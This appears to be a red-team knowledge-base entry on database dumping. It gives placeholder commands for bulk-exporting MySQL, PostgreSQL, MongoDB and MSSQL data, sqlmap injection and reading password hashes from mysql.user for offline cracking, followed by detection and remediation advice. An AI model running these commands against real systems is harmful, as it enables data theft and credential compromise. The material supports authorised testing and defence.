---
id: COL-DATABASE-DUMP
title: "Database Dumping"
category: collection
attack: ["T1005", "T1213"]
platforms: ["linux", "windows", "network", "web"]
tags: ["database", "sqlmap", "mysqldump", "exfiltration"]
tools: ["mysqldump", "pg_dump", "mongodump", "impacket", "sqlmap", "bcp"]
risk: high
---
# Database Dumping

> **ATT&CK:** T1005, T1213 · **Category:** Collection · **Platforms:** linux, windows, network, web · **OPSEC risk:** high

## Overview

Database dumping is the bulk collection of data from a reachable database, either with legitimate client/export tools once you hold credentials or a foothold on the DB host (mysqldump, pg_dump, mongodump, bcp, impacket-mssqlclient) or via SQL injection from a web application (sqlmap). It is typically the objective of VAPT and red-team engagements where the crown-jewel data lives in a database, and is used both to prove impact and to harvest password hashes for offline cracking and further access.

## Commands

```bash
# Full MySQL/MariaDB logical dump; --single-transaction gives a consistent snapshot without locking tables.
mysqldump -h <TARGET> -u <USER> -p'<PASS>' --all-databases --single-transaction > dump.sql
# PostgreSQL custom-format dump of one database, password supplied non-interactively via env var.
PGPASSWORD='<PASS>' pg_dump -h <TARGET> -U <USER> -d <DATABASE> -Fc -f dump.dump
# Dump all MongoDB collections to BSON files under the output directory.
mongodump --uri "mongodb://<USER>:<PASS>@<TARGET>:27017" --out <OUTDIR>
# Interactive MSSQL shell; run 'SELECT name FROM sys.databases;' then enumerate and export.
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<TARGET> -windows-auth
# MSSQL bulk-copy a table straight out to comma-delimited CSV.
bcp "SELECT * FROM <DATABASE>.dbo.<TABLE>" queryout out.csv -S <TARGET> -U <USER> -P <PASS> -c -t,
# Enumerate databases over a SQL-injectable parameter (then -D <DB> --dump to extract).
sqlmap -u "http://<TARGET>/item.php?id=1" --batch --dbs
# Pull MySQL password hashes directly from the auth table (MySQL 5.7+ column) for offline cracking.
mysql -h <TARGET> -u <USER> -p'<PASS>' -e "SELECT user,authentication_string FROM mysql.user;"
```

## Detection & OPSEC

Database dumping is high-noise and high-value. Native DB audit logs capture it when enabled: MySQL general_log, PostgreSQL log_statement=all / pgaudit, MSSQL SQL Server Audit, and MongoDB auditLog record the connection and the mass SELECT/export. mysqldump/pg_dump/mongodump open long-lived sessions that read entire schemas, producing large result sets and large outbound transfers that network monitoring and DLP flag. impacket-mssqlclient presents a non-standard client fingerprint and often toggles xp_cmdshell, both detectable. sqlmap has a very recognizable request fingerprint (hundreds of injected requests, tamper patterns, time-based delays) that WAFs and IDS catch. Reads of credential tables (mysql.user, sys.sql_logins, pg_authid) and sudden full-table/all-database exports are specific, high-fidelity IOCs.

## Remediation

Enable and centrally collect database audit logging (pgaudit, MySQL audit plugin, SQL Server Audit, Mongo auditLog) and alert on full-table/all-database exports, off-hours bulk reads, and reads of credential tables. Enforce least-privilege DB accounts (no blanket SELECT across all schemas; no db_owner for application logins) and network-segment databases so only app servers can reach them. Apply egress filtering and DLP to catch large outbound dumps. Prevent SQL injection with parameterized queries and a tuned WAF; disable xp_cmdshell and restrict linked servers on MSSQL. Encrypt data at rest, store password columns with strong salted hashes, and apply row-level security and column-level encryption/tokenization to sensitive fields so a dump yields little usable data.

## References

- https://attack.mitre.org/techniques/T1005/
- https://github.com/sqlmapproject/sqlmap/wiki/Usage
- https://github.com/fortra/impacket

